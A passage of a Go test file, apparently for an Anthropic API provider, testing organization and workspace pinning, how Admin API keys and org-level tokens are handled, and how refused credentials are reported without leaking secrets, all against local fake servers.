			t.Errorf("organization_id %q: want it refused as typed with %q, got %v", value, want, errorSummaries(resp))
		}
		if resp.ResourceData != nil {
			t.Errorf("organization_id %q: a refused block must not hand out a client", value)
		}
	}
	api.mu.Lock()
	sent := len(api.requests)
	api.mu.Unlock()
	if sent != 0 {
		t.Errorf("the refused values sent %d request(s); they must send none", sent)
	}

	resp := configure(t, map[string]string{"organization_id": " " + testOrg + " ", "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Errorf("the UUID must be accepted with spaces around it, got %v", errs)
	}
}

// organization_id = "unchecked" turns the organization check off: Configure
// sends no request, succeeds even when nothing is reachable, and every run
// carries a warning saying the organization is unverified.
func TestUncheckedOrganizationIDSkipsTheCheck(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t)
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-env")

	resp := configure(t, map[string]string{"organization_id": "unchecked", "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	api.mu.Lock()
	sent := len(api.requests)
	api.mu.Unlock()
	if sent != 0 {
		t.Errorf("the provider sent %d request(s) at configure time; with the check off it must send none", sent)
	}
	var warned bool
	for _, d := range resp.Diagnostics.Warnings() {
		if d.Summary() == "Organization check disabled" && strings.Contains(d.Detail(), `organization_id = "unchecked"`) {
			warned = true
			if at, ok := d.(interface{ Path() path.Path }); !ok || !at.Path().Equal(path.Root("organization_id")) {
				t.Errorf("the warning must point at organization_id, got %v", d)
			}
		}
	}
	if !warned {
		t.Errorf("every run must warn that the check is off; warnings: %v", resp.Diagnostics.Warnings())
	}

	// Nothing reachable at all: still no error, because nothing is probed.
	resp = configure(t, map[string]string{"organization_id": "unchecked", "base_url": "http://127.0.0.1:9"})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("with the check off an unreachable endpoint must not fail Configure; got %v", errs)
	}
}

// organization_id = "unchecked" makes no identity request, so a workspace pin
// next to it could never be checked. That combination stops the run before
// any request is made.
func TestWorkspacePinNeedsTheOrganizationCheck(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t)
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-env")

	resp := configure(t, map[string]string{"organization_id": "unchecked", "workspace_id": testWorkspace, "base_url": api.URL})
	errs := resp.Diagnostics.Errors()
	if len(errs) != 1 || errs[0].Summary() != "workspace_id needs the organization check" || !strings.Contains(errs[0].Detail(), `"unchecked"`) {
		t.Fatalf("want the combination refused, got %v", errorSummaries(resp))
	}
	if resp.ResourceData != nil {
		t.Error("a refused block must not hand out a client")
	}
	api.mu.Lock()
	sent := len(api.requests)
	api.mu.Unlock()
	if sent != 0 {
		t.Errorf("the refused combination sent %d request(s); it must send none", sent)
	}
}

// An Admin API key is an organization-level credential: the models probe
// rejects it, the Admin API's organization endpoint names its organization,
// and the run warns that it reaches only organization-level resources. It acts
// in no workspace, so a workspace pin alongside it is refused.
func TestAdminAPIKeyIsVerifiedThroughTheAdminAPI(t *testing.T) {
	isolateEnv(t)
	var paths []string
	admin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		paths = append(paths, r.URL.Path)
		w.Header().Set("content-type", "application/json")
		if r.URL.Path != "/v1/organizations/me" {
			w.WriteHeader(http.StatusUnauthorized)
			_, _ = w.Write([]byte(`{"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}`))
			return
		}
		w.Header().Set("anthropic-organization-id", testOrg)
		_, _ = w.Write([]byte(`{"id":"` + testOrg + `","name":"Acme","type":"organization"}`))
	}))
	t.Cleanup(admin.Close)
	t.Setenv("ANTHROPIC_API_KEY", "an-admin-api-key")

	resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": admin.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Fatalf("an Admin API key for the pinned organization must configure, got %v", errs)
	}
	if w := resp.Diagnostics.Warnings(); len(w) != 1 || !strings.Contains(w[0].Detail(), testOrg) || !strings.Contains(w[0].Detail(), "organization-level credential") || !strings.Contains(w[0].Detail(), "an Admin API key") {
		t.Fatalf("the run must report the organization and the credential's reach, got %v", w)
	}
	// A list of what the key can manage goes out of date as resources are added.
	if w := resp.Diagnostics.Warnings(); !strings.Contains(w[0].Detail(), "workspace-level resources") || strings.Contains(w[0].Detail(), "It can manage") {
		t.Fatalf("the run must say what an Admin API key can't manage and not list what it can, got %v", w)
	}
	if strings.Join(paths, " ") != "/v1/models /v1/organizations/me" {
		t.Fatalf("expected the models probe then the organization probe, got %v", paths)
	}

	// Another organization's Admin API key configures nothing.
	resp = configure(t, map[string]string{"organization_id": "22222222-2222-2222-2222-222222222222", "base_url": admin.URL})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Organization check failed" || resp.ResourceData != nil {
		t.Fatalf("want the organization mismatch error, got %v", errorSummaries(resp))
	}

	// A workspace pin cannot be checked against a credential that acts in none.
	resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": testWorkspace, "base_url": admin.URL})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Workspace check failed" || !strings.Contains(errs[0].Detail(), "cannot be combined with workspace_id") || resp.ResourceData != nil {
		t.Fatalf("want the workspace check to refuse an organization-level credential, got %v", errorSummaries(resp))
	}

	// An `org:admin` token reaches the same endpoints, but the run must not
	// call it an Admin API key or say it cannot manage service accounts.
	t.Setenv("ANTHROPIC_API_KEY", "")
	t.Setenv("ANTHROPIC_AUTH_TOKEN", "tok-org-admin")
	resp = configure(t, map[string]string{"organization_id": testOrg, "base_url": admin.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Fatalf("an org:admin token for the pinned organization must configure, got %v", errs)
	}
	if w := resp.Diagnostics.Warnings(); len(w) != 1 || strings.Contains(w[0].Detail(), "Admin API key") || !strings.Contains(w[0].Detail(), "an `org:admin` login or federation token") {
		t.Fatalf("the run must describe an org:admin token, not an Admin API key, got %v", w)
	}
	// An org:admin federation token can manage tunnels, which are workspace-level.
	if w := resp.Diagnostics.Warnings(); strings.Contains(w[0].Detail(), "no workspace-level resources") {
		t.Fatalf("the run must not say an org:admin token manages no workspace-level resources, got %v", w)
	}
}

// A key that says it is an Admin API key is sure to be rejected by the models
// probe, so a provider start spends no request on it.
func TestAnAdminAPIKeyByItsPrefixSkipsTheModelsProbe(t *testing.T) {
	isolateEnv(t)
	var mu sync.Mutex
	var paths []string
	rejected := false
	admin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		paths = append(paths, r.URL.Path)
		w.Header().Set("content-type", "application/json")
		if r.URL.Path != "/v1/organizations/me" || rejected {
			w.WriteHeader(http.StatusUnauthorized)
			_, _ = w.Write([]byte(`{"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}`))
			return
		}
		w.Header().Set("anthropic-organization-id", testOrg)
		_, _ = w.Write([]byte(`{"id":"` + testOrg + `","name":"Acme","type":"organization"}`))
	}))
	t.Cleanup(admin.Close)
	// start configures one block and returns the requests that took.
	start := func(reject bool, attrs map[string]string) (provider.ConfigureResponse, string) {
		mu.Lock()
		paths, rejected = nil, reject
		mu.Unlock()
		attrs["organization_id"], attrs["base_url"] = testOrg, admin.URL
		resp := configure(t, attrs)
		mu.Lock()
		defer mu.Unlock()
		return resp, strings.Join(paths, " ")
	}

	for _, from := range []string{"the environment", "the block"} {
		attrs := map[string]string{}
		if from == "the block" {
			attrs["api_key"] = "sk-ant-admin01-test"
		} else {
			t.Setenv("ANTHROPIC_API_KEY", "sk-ant-admin01-test")
		}
		resp, requests := start(false, attrs)
		t.Setenv("ANTHROPIC_API_KEY", "")
		if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
			t.Fatalf("from %s: an Admin API key for the pinned organization must configure, got %v", from, errs)
		}
		if w := resp.Diagnostics.Warnings(); len(w) != 1 || !strings.Contains(w[0].Detail(), testOrg) || !strings.Contains(w[0].Detail(), "organization-level credential, an Admin API key") {
			t.Fatalf("from %s: the run must report the organization and the credential's reach, got %v", from, w)
		}
		if requests != "/v1/organizations/me" {
			t.Fatalf("from %s: expected the organization probe alone, got %q", from, requests)
		}
	}

	// A rejected key reports what the organization endpoint said.
	resp, requests := start(true, map[string]string{"api_key": "sk-ant-admin01-test"})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Authentication failed" || !strings.Contains(errs[0].Detail(), "/v1/organizations/me") || resp.ResourceData != nil {
		t.Fatalf("want the organization endpoint's error, got %v", errorSummaries(resp))
	}
	if requests != "/v1/organizations/me" {
		t.Fatalf("expected the organization probe alone, got %q", requests)
	}

	// The same text sent as a token is not a key, so it keeps the usual order.
	resp, requests = start(false, map[string]string{"auth_token": "sk-ant-admin01-test"})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	if requests != "/v1/models /v1/organizations/me" {
		t.Fatalf("expected the models probe then the organization probe, got %q", requests)
	}
}

// The models probe refuses a key that isn't scoped to a workspace with a 400.
func TestKeyNotScopedToAWorkspaceIsVerifiedThroughTheAdminAPI(t *testing.T) {
	isolateEnv(t)
	var mu sync.Mutex
	var named []string // the anthropic-workspace-id header of each request
	api := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("content-type", "application/json")
		workspace := r.Header.Get("anthropic-workspace-id")
		mu.Lock()
		named = append(named, workspace)
		mu.Unlock()
		// A request that names a workspace acts in it, like one from a key
		// scoped to that workspace. The key reaches testWorkspace alone.
		if r.URL.Path != "/v1/organizations/me" && workspace == testWorkspace {
			w.Header().Set("anthropic-organization-id", testOrg)
			w.Header().Set("anthropic-workspace-id", testWorkspace)
			_, _ = w.Write([]byte(`{"data":[]}`))
			return
		}
		if r.URL.Path != "/v1/organizations/me" && workspace != "" {
			w.WriteHeader(http.StatusNotFound)
			_, _ = w.Write([]byte(`{"type":"error","error":{"type":"not_found_error","message":"workspace not found"}}`))
			return
		}
		if r.URL.Path != "/v1/organizations/me" {
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte(`{"type":"error","error":{"type":"invalid_request_error","message":"This API key is not scoped to a workspace, so this request must include the anthropic-workspace-id header with the ID of the workspace to use. Add the header, or use an API key that is scoped to a workspace."}}`))
			return
		}
		w.Header().Set("anthropic-organization-id", testOrg)
		_, _ = w.Write([]byte(`{"id":"` + testOrg + `","name":"Acme","type":"organization"}`))
	}))
	t.Cleanup(api.Close)
	t.Setenv("ANTHROPIC_API_KEY", "a-key-with-no-workspace")

	resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Fatalf("a key of the pinned organization must configure, got %v", errs)
	}
	w := resp.Diagnostics.Warnings()
	if len(w) != 1 || !strings.Contains(w[0].Detail(), testOrg) || !strings.Contains(w[0].Detail(), "isn't scoped to a workspace") || !strings.Contains(w[0].Detail(), "role") {
		t.Fatalf("the run must report the organization and describe the key, got %v", w)
	}
	if strings.Contains(w[0].Detail(), "Admin API key") || strings.Contains(w[0].Detail(), "It can manage") {
		t.Fatalf("the run must not call the key an Admin API key or promise what it can manage, got %v", w)
	}

	resp = configure(t, map[string]string{"organization_id": "22222222-2222-2222-2222-222222222222", "base_url": api.URL})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Organization check failed" || resp.ResourceData != nil {
		t.Fatalf("want the organization mismatch error, got %v", errorSummaries(resp))
	}

	// workspace_id selects the workspace for such a key: the run acts there,
	// and every request after the first probe names it.
	mu.Lock()
	named = nil
	mu.Unlock()
	resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": testWorkspace, "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Fatalf("workspace_id must select the workspace for a key that isn't scoped to one, got %v", errs)
	}
	data := resp.ResourceData.(*platform.ProviderData)
	if data.WorkspaceID != testWorkspace || data.OrganizationScoped {
		t.Errorf("WorkspaceID = %q, OrganizationScoped = %t, want %q, false", data.WorkspaceID, data.OrganizationScoped, testWorkspace)
	}
	if w := resp.Diagnostics.Warnings(); len(w) != 1 || !strings.Contains(w[0].Detail(), "workspace "+testWorkspace) {
		t.Errorf("the run must report the workspace it acts in, got %v", w)
	}
	var ignored any
	if err := data.Client.Get(context.Background(), "v1/models?limit=1", nil, &ignored); err != nil {
		t.Fatalf("a resource's request must act in the workspace: %v", err)
	}
	mu.Lock()
	got := slices.Clone(named)
	mu.Unlock()
	// The first check (the models probe, then the Admin API) names none; the
	// second check and the resource's request name the workspace.
	if want := []string{"", "", testWorkspace, testWorkspace}; !slices.Equal(got, want) {
		t.Errorf("want the requests to name the workspaces %q, got %q", want, got)
	}

	// A workspace the key can't reach stops the run, naming the workspace.
	resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": "wrkspc_01other", "base_url": api.URL})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Workspace check failed" || !strings.Contains(errs[0].Detail(), "wrkspc_01other") || resp.ResourceData != nil {
		t.Fatalf("want the workspace check to refuse a workspace the key can't reach, got %v", errorSummaries(resp))
	}
}

// refusingAPI answers every request with the same API error.
func refusingAPI(t *testing.T, status int, errType, message string) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(apiError(status, errType, message))
	t.Cleanup(srv.Close)
	return srv
}

// apiError answers a request with an API error.
func apiError(status int, errType, message string) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("content-type", "application/json")
		w.Header().Set("request-id", "req_test")
		// Keeps a server error from being retried, which only slows the test.
		w.Header().Set("x-should-retry", "false")
		w.WriteHeader(status)
		_, _ = w.Write([]byte(`{"type":"error","error":{"type":"` + errType + `","message":"` + message + `"}}`))
	}
}

// A credential the API refuses says nothing about organization_id, so the error
// is not reported there. It names where the credential came from and shows the
// API's message rather than the whole response.
func TestRefusedCredentialIsAnAuthenticationFailure(t *testing.T) {
	const secret = "tok-refused-credential"
	refusals := map[string]struct {
		status           int
		errType, message string
	}{
		"401": {http.StatusUnauthorized, "authentication_error", "invalid x-api-key"},
		"403": {http.StatusForbidden, "permission_error", "Not allowed"},
	}
	// setUp prepares the environment and returns the block's credential settings.
	sources := []struct {
		name  string
		setUp func(t *testing.T, dir, url string) map[string]string
		want  string
	}{
		{"block_api_key", func(*testing.T, string, string) map[string]string {
			return map[string]string{"api_key": secret}
		}, "the provider block's api_key"},
		// An Admin API key makes only the second start-up request.
		{"block_admin_api_key", func(*testing.T, string, string) map[string]string {
			return map[string]string{"api_key": "sk-ant-admin01-" + secret}
		}, "the provider block's api_key"},
		{"block_auth_token", func(*testing.T, string, string) map[string]string {
			return map[string]string{"auth_token": secret}
		}, "the provider block's auth_token"},
		{"env_api_key", func(t *testing.T, _, _ string) map[string]string {
			t.Setenv("ANTHROPIC_API_KEY", secret)
			return nil
		}, "the ANTHROPIC_API_KEY environment variable"},
		{"env_auth_token", func(t *testing.T, _, _ string) map[string]string {
			t.Setenv("ANTHROPIC_AUTH_TOKEN", secret)
			return nil
		}, "the ANTHROPIC_AUTH_TOKEN environment variable"},
		{"empty_block_auth_token", func(t *testing.T, _, _ string) map[string]string {
			t.Setenv("ANTHROPIC_AUTH_TOKEN", secret)
			return map[string]string{"auth_token": ""}
		}, "the provider block's auth_token, which is empty"},
		{"empty_block_api_key", func(t *testing.T, _, _ string) map[string]string {
			t.Setenv("ANTHROPIC_API_KEY", secret)
			return map[string]string{"api_key": ""}
		}, "the provider block's api_key, which is empty"},
		{"block_profile", func(t *testing.T, dir, url string) map[string]string {
			writeProfile(t, dir, "work", secret, url)
			return map[string]string{"profile": "work"}
		}, `the profile "work" that the provider block names`},
		{"env_profile", func(t *testing.T, dir, _ string) map[string]string {
			writeProfile(t, dir, "work", secret, "")
			t.Setenv("ANTHROPIC_PROFILE", "work")
			return nil
		}, `the profile "work" that the ANTHROPIC_PROFILE environment variable names`},
		{"empty_block_api_key_and_env_profile", func(t *testing.T, dir, _ string) map[string]string {
			writeProfile(t, dir, "work", secret, "")
			t.Setenv("ANTHROPIC_PROFILE", "work")
			return map[string]string{"api_key": ""}
		}, `the profile "work" that the ANTHROPIC_PROFILE environment variable names`},
		// isolateEnv restores the variable, which has to be absent rather than
		// empty for the active profile to load.
		{"active_profile", func(t *testing.T, dir, _ string) map[string]string {
			writeProfile(t, dir, "default", secret, "")
			if err := os.Unsetenv("ANTHROPIC_PROFILE"); err != nil {
				t.Fatal(err)
			}
			return nil
		}, "the environment (the workload identity federation variables if they are set, otherwise the `ant` CLI's active profile)"},
	}
	for status, refusal := range refusals {
		for _, source := range sources {
			t.Run(status+"/"+source.name, func(t *testing.T) {
				dir := isolateEnv(t)
				api := refusingAPI(t, refusal.status, refusal.errType, refusal.message)
				attrs := map[string]string{"organization_id": testOrg, "base_url": api.URL}
				for k, v := range source.setUp(t, dir, api.URL) {
					attrs[k] = v
				}
				// A block that names a profile uses the endpoint the profile records.
				if _, ok := attrs["profile"]; ok {
					delete(attrs, "base_url")
				}

				resp := configure(t, attrs)
				errs := resp.Diagnostics.Errors()
				if len(errs) != 1 || errs[0].Summary() != "Authentication failed" || resp.ResourceData != nil {
					t.Fatalf("want only the authentication error, got %v", errorSummaries(resp))
				}
				if d, ok := errs[0].(interface{ Path() path.Path }); ok {
					t.Errorf("the error must not point at an attribute, got %s", d.Path())
				}
				detail := errs[0].Detail()
				for _, want := range []string{"the credential from " + source.want + ":\n", refusal.message, "Check that the credential is complete and still active"} {
					if !strings.Contains(detail, want) {
						t.Errorf("detail should contain %q, got:\n%s", want, detail)
					}
				}
				for _, unwanted := range []string{`{"`, secret} {
					if strings.Contains(detail, unwanted) {
						t.Errorf("detail must not contain %q, got:\n%s", unwanted, detail)
					}
				}
			})
		}
	}
}

// Any other failed check does not show that the credential is at fault, so it is
// still reported on organization_id.
func TestOtherFailedChecksAreNotAuthenticationFailures(t *testing.T) {
	// The first start-up request refuses a valid organization-level credential
	// too, so a server error on the second one must not blame the credential.
	refusedThenFailed := http.NewServeMux()
	refusedThenFailed.Handle("/v1/models", apiError(http.StatusUnauthorized, "authentication_error", "invalid x-api-key"))
	refusedThenFailed.Handle("/v1/organizations/me", apiError(http.StatusInternalServerError, "api_error", "boom"))
	for name, c := range map[string]struct {
		key     string
		handler http.Handler
	}{
		"404":          {"tok-env-key", apiError(http.StatusNotFound, "api_error", "boom")},
		"500":          {"tok-env-key", apiError(http.StatusInternalServerError, "api_error", "boom")},
		"401_then_500": {"tok-env-key", refusedThenFailed},
		// An Admin API key makes only the second request.
		"admin_key_500": {"sk-ant-admin01-test", refusedThenFailed},
	} {
		t.Run(name, func(t *testing.T) {
			isolateEnv(t)
			t.Setenv("ANTHROPIC_API_KEY", c.key)
			api := httptest.NewServer(c.handler)
			t.Cleanup(api.Close)

			resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL})
			errs := resp.Diagnostics.Errors()
			if len(errs) != 1 || errs[0].Summary() != "Organization check failed" || resp.ResourceData != nil {
				t.Fatalf("want only the organization check error, got %v", errorSummaries(resp))
			}
			if d, ok := errs[0].(interface{ Path() path.Path }); !ok || !d.Path().Equal(path.Root("organization_id")) {
				t.Errorf("the error should be reported on organization_id, got %v", errs[0])
			}
		})
	}
}
